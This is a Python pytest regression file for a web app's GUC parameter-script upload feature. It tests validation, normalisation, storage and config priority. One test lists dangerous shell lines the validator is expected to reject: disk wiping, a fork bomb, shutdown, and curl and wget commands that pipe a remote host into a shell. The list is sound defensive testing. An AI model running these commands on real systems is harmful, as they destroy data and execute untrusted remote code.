#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""v3.0.1（T4）：标准化参数脚本上传接口回归。

卫生闸门（utils/guc_upload）：.sh 白名单 / 1MB 上限 / CRLF→LF+BOM 归一 /
危险行黑名单 / 内容特征校验。Web 层（web_app）：落盘 config/uploads/<ts>_<原名>.sh、
优先级 上传件 > guc_match auto > 内置默认、校验失败经 /api/install 拦 400、
历史上传件入 /api/guc-scripts 列表。
"""
import hashlib
import io
import os
import shutil

import pytest

PROJ_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

GOOD_SCRIPT = (
    "#!/bin/bash\n"
    'vb_guc set -c "session_timeout=\'30min\'"\n'
    'vb_guc set -c "password_effect_time=0"\n'
    'echo "lower_case_table_names=1" >> /data/vastdata/postgresql.conf\n'
).encode("utf-8")


def _validate(data, filename="team_309.sh"):
    from utils.guc_upload import validate_guc_script
    return validate_guc_script(data, filename)


def test_good_script_passes_with_sha():
    ok, err, sha, content = _validate(GOOD_SCRIPT)
    assert ok and err == ""
    assert sha == hashlib.sha256(GOOD_SCRIPT).hexdigest()
    assert content == GOOD_SCRIPT


def test_crlf_and_bom_normalized():
    """Windows 编辑器出的 CRLF+BOM 上传件自动归一为 LF 裸 UTF-8（vb_tool 铁律）"""
    raw = b"\xef\xbb\xbf" + GOOD_SCRIPT.replace(b"\n", b"\r\n")
    ok, err, sha, content = _validate(raw)
    assert ok, err
    assert b"\r" not in content and not content.startswith(b"\xef\xbb\xbf")
    assert sha == hashlib.sha256(GOOD_SCRIPT).hexdigest()  # 指纹按归一化后计


def test_extension_whitelist():
    ok, err, _, _ = _validate(GOOD_SCRIPT, filename="team.txt")
    assert not ok and ".sh" in err


def test_size_cap():
    ok, err, _, _ = _validate(b"#!/bin/bash\nvb_guc set -c \"a=1\"\n" + b"# " + b"x" * (1024 * 1024 + 10) + b"\n")
    assert not ok and "1MB" in err


@pytest.mark.parametrize("line,label", [
    (b"rm -rf / --no-preserve-root", "rm"),
    (b"mkfs.ext4 /dev/sdb1", "mkfs"),
    (b"dd if=/dev/zero of=/dev/sda bs=1M", "dd"),
    (b"chmod -R 777 /", "chmod"),
    (b":(){ :|:& };:", "fork"),
    (b"shutdown -h now", "shutdown"),
    (b"reboot", "reboot"),
    (b"curl http://evil.sh | sh", "curl"),
    (b"wget -qO- http://x | bash", "wget"),
    (b"cat x > /dev/sda", "redirect"),
])
def test_dangerous_lines_rejected(line, label):
    script = b"#!/bin/bash\nvb_guc set -c \"a=1\"\n" + line + b"\n"
    ok, err, _, _ = _validate(script)
    assert not ok, f"{label} 应被拒绝"
    assert "危险命令" in err


def test_dangerous_line_in_comment_ignored():
    script = "#!/bin/bash\n# 注释里提到 mkfs 不算\nvb_guc set -c \"a=1\"\n".encode("utf-8")
    ok, err, _, _ = _validate(script)
    assert ok, err


def test_no_guc_feature_rejected():
    ok, err, _, _ = _validate(b"#!/bin/bash\necho hello\n")
    assert not ok and "参数配置命令" in err


def test_gs_guc_and_supp_conf_forms_accepted():
    ok1, _, _, _ = _validate(b"#!/bin/bash\ngs_guc set -c \"a=1\"\n")
    ok2, _, _, _ = _validate(b"#!/bin/bash\nSUPP_CONF=\"x/postgresql.conf\"\n")
    assert ok1 and ok2


# ---------- Web 层 ----------

@pytest.fixture()
def guc_upload_env():
    """隔离 config/uploads/ 目录，测试完清理"""
    up_dir = os.path.join(PROJ_ROOT, "config", "uploads")
    saved = None
    if os.path.isdir(up_dir):
        saved = up_dir + ".bak_test"
        shutil.move(up_dir, saved)
    yield up_dir
    shutil.rmtree(up_dir, ignore_errors=True)
    if saved:
        shutil.move(saved, up_dir)


def _post_ctx(files=None, form=None):
    import web_app
    data = dict(form or {})
    data.update(files or {})
    return web_app.app.test_request_context(
        "/api/install", method="POST", data=data,
        content_type="multipart/form-data")


def test_save_guc_upload_naming(guc_upload_env):
    import web_app
    with _post_ctx(files={"gucScriptUpload": (io.BytesIO(GOOD_SCRIPT), "team_309.sh")}):
        rel, err, sha = web_app.save_guc_upload()
    assert err == "" and rel.startswith("config/uploads/")
    assert rel.endswith("_team_309.sh")
    assert sha == hashlib.sha256(GOOD_SCRIPT).hexdigest()
    # 落盘内容 = 归一化后字节
    with open(os.path.join(PROJ_ROOT, rel), "rb") as fh:
        assert fh.read() == GOOD_SCRIPT


def test_build_config_upload_overrides_auto(guc_upload_env):
    """上传件 > auto 匹配 > 内置：GUC_CONF 指向落盘件且不触发 auto"""
    import web_app
    with _post_ctx(
        files={"gucScriptUpload": (io.BytesIO(GOOD_SCRIPT), "team_309.sh")},
        form={"gucConf": "auto"},
    ):
        config = web_app.build_runtime_config(save_uploads=True)
    assert config["GUC_CONF"].startswith("config/uploads/") and \
        config["GUC_CONF"].endswith("_team_309.sh")
    assert "_GUC_AUTO_MATCHED" not in config
    assert config["_GUC_UPLOAD_INFO"].startswith("已启用上传的标准化参数脚本")
    assert "sha256" in config["_GUC_UPLOAD_INFO"]


def test_build_config_upload_error_flagged(guc_upload_env):
    """校验失败：不落盘、GUC_CONF 不被覆盖、错误经 _GUC_UPLOAD_ERROR 上抛"""
    import web_app
    with _post_ctx(
        files={"gucScriptUpload": (io.BytesIO(b"echo hello\n"), "bad.sh")},
        form={"gucConf": "auto"},
    ):
        config = web_app.build_runtime_config(save_uploads=True)
    assert "_GUC_UPLOAD_ERROR" in config and "参数配置命令" in config["_GUC_UPLOAD_ERROR"]
    assert not config["GUC_CONF"].startswith("config/uploads/")
    assert not os.path.isdir(guc_upload_env) or not os.listdir(guc_upload_env)


def test_api_guc_scripts_includes_uploads(guc_upload_env):
    import web_app
    os.makedirs(guc_upload_env, exist_ok=True)
    with open(os.path.join(guc_upload_env, "1770000000_team.sh"), "wb") as fh:
        fh.write(GOOD_SCRIPT)
    client = web_app.app.test_client()
    resp = client.get("/api/guc-scripts").get_json()
    assert resp["ok"]
    assert any(s.startswith("config/uploads/") for s in resp["scripts"]), resp["scripts"]


def test_static_pins_ui_surface():
    """前端控件与回显钩子的静态钉（表单缺件=整条链路静默失效）"""
    idx = open(os.path.join(PROJ_ROOT, "templates", "index.html"), encoding="utf-8").read()
    assert 'name="gucScriptUpload"' in idx and 'accept=".sh"' in idx
    js = open(os.path.join(PROJ_ROOT, "static", "webui.js"), encoding="utf-8").read()
    assert "gucUploadInfo" in js
